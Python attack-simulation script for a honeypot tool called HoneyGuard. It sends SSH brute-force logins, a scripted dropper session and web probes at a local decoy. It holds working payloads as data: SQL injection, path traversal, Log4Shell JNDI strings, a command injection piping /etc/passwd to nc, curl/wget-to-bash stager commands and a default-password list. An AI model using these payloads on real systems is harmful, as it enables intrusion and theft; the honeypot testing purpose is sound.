import argparse
import random
import socket
import sys
import time
from pathlib import Path
from typing import Optional
import paramiko
import requests

# Add project root to path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

if sys.platform == "win32":
    try:
        sys.stdout.reconfigure(encoding="utf-8")
        sys.stderr.reconfigure(encoding="utf-8")
    except Exception:
        pass

from core.config import settings

# Simulated RFC 5737 TEST-NET & loopback pools so local campaigns populate diverse map origins
SIMULATED_HTTP_IPS = [
    "198.51.100.14",
    "203.0.113.27",
    "192.0.2.88",
    "198.51.100.73",
    "203.0.113.105",
    "192.0.2.199",
    "198.51.100.211",
    "203.0.113.242",
]

SIMULATED_SSH_LOOPBACKS = [
    "127.0.0.2",
    "127.0.0.3",
    "127.0.0.4",
    "127.0.0.5",
    "127.0.0.6",
    "127.0.0.7",
]

SSH_CREDS_POOL = [
    ("root", "root"),
    ("admin", "admin"),
    ("root", "123456"),
    ("root", "toor"),
    ("ubuntu", "ubuntu"),
    ("support", "support2026!"),
    ("test", "test"),
    ("user", "password"),
    ("oracle", "oracle"),
    ("ubnt", "ubnt"),
]

HTTP_PAYLOADS = [
    # SQL Injection
    ("POST", "/login", {"username": "admin' OR '1'='1", "password": "password"}, {}),
    ("GET", "/api/products?category=1' UNION SELECT username,password,email FROM admin_users--", None, {"User-Agent": "sqlmap/1.6.12#stable"}),
    ("GET", "/users/search?id=1 AND (SELECT 9999 FROM (SELECT(SLEEP(5)))a)", None, {"User-Agent": "Mozilla/5.0"}),

    # Path Traversal
    ("GET", "/static/../../../../../../etc/passwd", None, {"User-Agent": "Nikto/2.1.6"}),
    ("GET", "/view?file=..%2f..%2f..%2f..%2fwin.ini", None, {"User-Agent": "Mozilla/5.0"}),

    # Sensitive Leaks & Admin Probing
    ("GET", "/.env", None, {"User-Agent": "Go-http-client/1.1"}),
    ("GET", "/.git/config", None, {"User-Agent": "Nuclei - Open-source project"}),
    ("GET", "/wp-config.php.bak", None, {"User-Agent": "WPScan v3.8.22"}),
    ("POST", "/wp-login.php", {"log": "administrator", "pwd": "SuperSecretPassword123"}, {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}),
    ("POST", "/phpmyadmin/index.php", {"pma_username": "root", "pma_password": "toor"}, {"User-Agent": "Mozilla/5.0"}),
    ("GET", "/actuator/env", None, {"User-Agent": "Mozilla/5.0"}),

    # Exploit Strings (Log4Shell & Command Injection)
    ("GET", "/search?q=${jndi:ldap://198.51.100.42:1389/Exploit}", None, {"User-Agent": "${jndi:ldap://log4shell-c2.evil/poc}"}),
    ("POST", "/api/v1/ping", {"host": "127.0.0.1; cat /etc/passwd | nc 198.51.100.42 4444"}, {"User-Agent": "curl/7.68.0"}),
]

SSH_COMMANDS_POOL = [
    "uname -a",
    "whoami",
    "id",
    "cat /etc/passwd",
    "cat /etc/os-release",
    "ps aux",
    "wget http://198.51.100.42/botnet_stager.sh && chmod +x botnet_stager.sh && ./botnet_stager.sh",
    "curl -s http://198.51.100.42/payload.sh | bash",
    "exit",
]


def _open_ssh_socket(host: str, port: int, source_ip: Optional[str] = None) -> socket.socket:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(4.0)
    if source_ip and host in ("127.0.0.1", "localhost") and source_ip.startswith("127."):
        try:
            sock.bind((source_ip, 0))
        except Exception:
            pass
    sock.connect((host, port))
    return sock


def simulate_ssh_bruteforce(host="127.0.0.1", port: Optional[int] = None, count: int = 3, custom_ip: Optional[str] = None):
    port = port or settings.HONEYPOT_SSH_PORT
    print(f"[*] Starting SSH Brute Force attack against {host}:{port} ({count} attempts)...")
    for user, pwd in random.sample(SSH_CREDS_POOL, min(count, len(SSH_CREDS_POOL))):
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        src_ip = custom_ip or random.choice(SIMULATED_SSH_LOOPBACKS)
        try:
            print(f"    [-] Attempting SSH login -> User: {user} | Pass: {pwd}")
            sock = _open_ssh_socket(host, port, src_ip)
            client.connect(host, port=port, username=user, password=pwd, sock=sock, timeout=3, banner_timeout=3)
            print("    [+] Login succeeded (decoy session established).")
        except Exception as e:
            print(f"    [!] Result: {e}")
        finally:
            client.close()
        time.sleep(0.25)


def simulate_ssh_interactive_dropper(host="127.0.0.1", port: Optional[int] = None, custom_ip: Optional[str] = None):
    port = port or settings.HONEYPOT_SSH_PORT
    print(f"[*] Simulating Post-Exploitation SSH Malware Ingress against {host}:{port}...")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    src_ip = custom_ip or random.choice(SIMULATED_SSH_LOOPBACKS)
    try:
        sock = _open_ssh_socket(host, port, src_ip)
        client.connect(host, port=port, username="root", password="root_backdoor_password", sock=sock, timeout=3)

        channel = client.invoke_shell()
        time.sleep(0.4)

        for cmd in SSH_COMMANDS_POOL:
            print(f"    [>] Executing attacker command in decoy shell: {cmd}")
            channel.send(cmd + "\n")
            time.sleep(0.3)
            if channel.recv_ready():
                channel.recv(4096)

        channel.close()
        print("[+] Interactive SSH dropper simulation complete.")
    except Exception as e:
        print(f"[!] SSH interactive failed: {e}")
    finally:
        client.close()


def _send_http_probe(base_url: str, method: str, path: str, data, headers: dict, custom_ip: Optional[str] = None):
    req_headers = dict(headers or {})
    req_headers.setdefault("X-Forwarded-For", custom_ip or random.choice(SIMULATED_HTTP_IPS))
    url = f"{base_url}{path}"
    if method == "GET":
        return requests.get(url, headers=req_headers, timeout=3)
    return requests.post(url, data=data, headers=req_headers, timeout=3)


def simulate_http_attacks(host="127.0.0.1", port: Optional[int] = None, count: int = 5, custom_ip: Optional[str] = None):
    port = port or settings.HONEYPOT_HTTP_PORT
    base_url = f"http://{host}:{port}"
    print(f"[*] Starting Web Application Exploit & Recon Probes against {base_url} ({count} probes)...")

    selected = random.sample(HTTP_PAYLOADS, min(count, len(HTTP_PAYLOADS)))
    for method, path, data, headers in selected:
        try:
            print(f"    [-] Sending {method} {path} (UA: {headers.get('User-Agent', 'Default')})")
            resp = _send_http_probe(base_url, method, path, data, headers, custom_ip=custom_ip)
            print(f"        -> Status Code: {resp.status_code} (Length: {len(resp.text)} bytes)")
        except Exception as e:
            print(f"    [!] Error sending request: {e}")
        time.sleep(0.25)


def run_single_simulation(
    scenario: str,
    custom_ip: Optional[str] = None,
    ssh_port: Optional[int] = None,
    http_port: Optional[int] = None,
    count: int = 5,
):
    """Entry point for UI and CLI simulations."""
    s_port = ssh_port or settings.HONEYPOT_SSH_PORT
    h_port = http_port or settings.HONEYPOT_HTTP_PORT
    base_url = f"http://127.0.0.1:{h_port}"

    if scenario == "ssh_brute":
        simulate_ssh_bruteforce(port=s_port, count=count, custom_ip=custom_ip)
    elif scenario == "ssh_dropper":
        simulate_ssh_interactive_dropper(port=s_port, custom_ip=custom_ip)
    elif scenario == "http_probes":
        simulate_http_attacks(port=h_port, count=count, custom_ip=custom_ip)
    elif scenario == "sqli":
        for method, path, data, headers in [p for p in HTTP_PAYLOADS if "UNION" in p[1] or "SLEEP" in p[1] or p[1] == "/login"]:
            try:
                _send_http_probe(base_url, method, path, data, headers, custom_ip=custom_ip)
            except Exception:
                pass
            time.sleep(0.2)
    elif scenario == "traversal":
        for method, path, data, headers in [p for p in HTTP_PAYLOADS if "passwd" in p[1] or "win.ini" in p[1]]:
            try:
                _send_http_probe(base_url, method, path, data, headers, custom_ip=custom_ip)
            except Exception:
                pass
            time.sleep(0.2)
    elif scenario == "env_leak":
        for method, path, data, headers in [
            p for p in HTTP_PAYLOADS if ".env" in p[1] or ".git" in p[1] or "wp-config" in p[1] or "actuator" in p[1]
        ]:
            try:
                _send_http_probe(base_url, method, path, data, headers, custom_ip=custom_ip)
            except Exception:
                pass
            time.sleep(0.2)
    elif scenario == "log4shell":
        for method, path, data, headers in [p for p in HTTP_PAYLOADS if "jndi" in str(p)]:
            try:
                _send_http_probe(base_url, method, path, data, headers, custom_ip=custom_ip)
            except Exception:
                pass
            time.sleep(0.2)
    elif scenario == "all":
        simulate_ssh_bruteforce(port=s_port, count=4, custom_ip=custom_ip)
        simulate_http_attacks(port=h_port, count=6, custom_ip=custom_ip)
        simulate_ssh_interactive_dropper(port=s_port, custom_ip=custom_ip)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="HoneyGuard Attack Simulator & Red Team Campaign Tool")
    parser.add_argument(
        "--scenario",
        choices=["ssh_brute", "ssh_dropper", "http_probes", "sqli", "traversal", "env_leak", "log4shell", "all"],
        default="all",
        help="Attack scenario to trigger",
    )
    parser.add_argument("--count", type=int, default=5, help="Number of attempts/probes")
    parser.add_argument("--ssh-port", type=int, default=settings.HONEYPOT_SSH_PORT, help="Target SSH port")
    parser.add_argument("--http-port", type=int, default=settings.HONEYPOT_HTTP_PORT, help="Target HTTP port")
    parser.add_argument("--ip", type=str, default=None, help="Optional simulated attacker IP")

    args = parser.parse_args()
    print("=" * 65)
    print("  🔥 HONEYGUARD ATTACK SIMULATOR & THREAT INGESTION TESTER 🔥  ")
    print("=" * 65)

    run_single_simulation(
        scenario=args.scenario,
        custom_ip=args.ip,
        ssh_port=args.ssh_port,
        http_port=args.http_port,
        count=args.count,
    )

    print("\n[✔] Simulation run finished. Check your HoneyGuard Dashboard & SIEM logs!")
